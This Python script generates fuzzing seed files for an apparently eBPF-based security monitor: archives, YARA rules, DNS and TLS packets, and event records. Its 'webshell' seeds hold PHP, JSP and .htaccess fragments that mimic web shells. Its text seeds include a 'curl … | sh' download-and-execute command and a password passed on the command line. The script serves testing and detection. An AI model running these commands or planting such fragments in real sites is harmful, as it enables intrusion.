#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
"""Writes small valid inputs for the fuzz targets: seeds.py <corpus directory>."""
import bz2, gzip, io, lzma, os, re, ssl, struct, subprocess, sys, tarfile, zipfile

out = sys.argv[1]
root = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")


def put(target, name, data):
    d = os.path.join(out, target)
    os.makedirs(d, exist_ok=True)
    with open(os.path.join(d, "seed-" + name), "wb") as f:
        f.write(data)


files = {"a.sh": b"#!/bin/sh\necho hi\n", "d/b.txt": b"text " * 40}


def tar():
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w") as t:
        for n, d in files.items():
            i = tarfile.TarInfo(n)
            i.size = len(d)
            t.addfile(i, io.BytesIO(d))
    return b.getvalue()


def zipped(how):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", how) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def cpio():
    r = b""
    for n, d in [*files.items(), ("TRAILER!!!", b"")]:
        n = n.encode() + b"\0"
        h = [0, 0o100644, 0, 0, 1, 0, len(d), 0, 0, 0, 0, len(n), 0]
        r += b"070701" + b"".join(b"%08x" % v for v in h) + n
        r += b"\0" * (-len(r) % 4) + d
        r += b"\0" * (-len(r) % 4)
    return r


def ar(members):
    r = b"!<arch>\n"
    for n, d in members:
        r += b"%-16s%-12d%-6d%-6d%-8s%-10d`\n" % (n, 0, 0, 0, b"100644", len(d)) + d + b"\n" * (len(d) % 2)
    return r


t = tar()
put("archive", "tar", t)
put("archive", "tgz", gzip.compress(t, mtime=0))
put("archive", "txz", lzma.compress(t))
put("archive", "tbz", bz2.compress(t))
put("archive", "zip", zipped(zipfile.ZIP_STORED))
put("archive", "zip-deflate", zipped(zipfile.ZIP_DEFLATED))
put("archive", "cpio", cpio())
put("archive", "deb", ar([(b"debian-binary", b"2.0\n"), (b"data.tar.gz", gzip.compress(t, mtime=0))]))

for i, page in enumerate([
    b"<?php $a = $_POST['x']; $f = 'str' . 'rev'; echo $f($a); /* c */ ?>",
    b"<%@ page import=\"java.util.*\" %><% String c = request.getParameter(\"c\"); %>",
    b"AddType application/x-httpd-php .jpg\nphp_value auto_prepend_file x.jpg\n",
    b"\xff\xd8\xff\xe0JFIF<?php echo base64_decode($_GET[1]); ?>",
    b"<?php\nfunction a($b) { return chr(ord($b) ^ 3); }\n$x = \"\\x61\\142\"; ${'a'} = 1;",
    b"auto_append_file=x.png\n",
]):
    put("webshell", str(i), bytes([i]) + page)

put("yara", "rule", b'rule r { meta: a = "b" strings: $a = "ab" fullword $b = { 4? [2-] 4D ( 41 | 42 ) } '
    b'$c = /a(b|c)+d?$/i condition: ($a and not $b) or 2 of them or #c in (0..100) > 1 or uint16(@a[1]) == 3 }\0ab abcd MZ abbbd')
put("yara", "private", b'private rule p { condition: filesize > 0 } rule q : t1 t2 { strings: $x1 = "a" xor $x2 = "b" base64 '
    b"condition: p and all of ($x*) and for any of them : ( $ at entrypoint ) }\0ab")

name = b"\x07example\x03com\0"
q = struct.pack(">6H", 1, 0x100, 1, 0, 0, 0) + name + struct.pack(">2H", 1, 1)
put("net", "dns", q)
put("net", "dns-tcp", struct.pack(">H", len(q)) + q)
c = ssl.create_default_context()
c.set_alpn_protocols(["h2", "http/1.1"])
o = ssl.MemoryBIO()
s = c.wrap_bio(ssl.MemoryBIO(), o, server_hostname="example.com")
try:
    s.do_handshake()
except ssl.SSLWantReadError:
    pass
put("net", "tls", o.read())

for i, words in enumerate([
    ["bash", "-c", "curl -s http://example.com/a | sh"], ["python3", "-u", "-c", "import os; print(1)"],
    ["env", "-i", "A=b", "sh", "/tmp/x", "--token", "abc"], ["mysql", "-psecret", "--password=x", "u:p@h"],
    ["Failed password for invalid user a from 192.0.2.1 port 22 ssh2"], ["Accepted publickey for a from 2001:db8::1 port 9 ssh2: ED25519 SHA256:x"],
    ["bash", "-lc", "a='$(echo \"x\")' && cat <<E\n$a\nE"], ["perl", "-e", "print q{a}"], ["node", "--eval", "1"],
]):
    put("text", str(i), "\0".join(words).encode())

# One record of every kind and size (vigil.h), zero but for its kind.
with open(os.path.join(root, "crates/vigil-ebpf/vigil.h")) as f:
    header = f.read()
kinds = sorted({int(n) for n in re.findall(r"VIGIL_KIND_\w+\s*=?\s*(\d+)", header)})
sizes = [sum(map(int, n.split("+"))) for n in re.findall(r"_Static_assert\(sizeof\(struct vigil_(?:event|\w+_record)\) == ([\d +]+)", header)]
for k in kinds:
    for n in sizes:
        put("record", f"{k}-{n}", struct.pack("<I", k) + b"\0" * (n - 4))
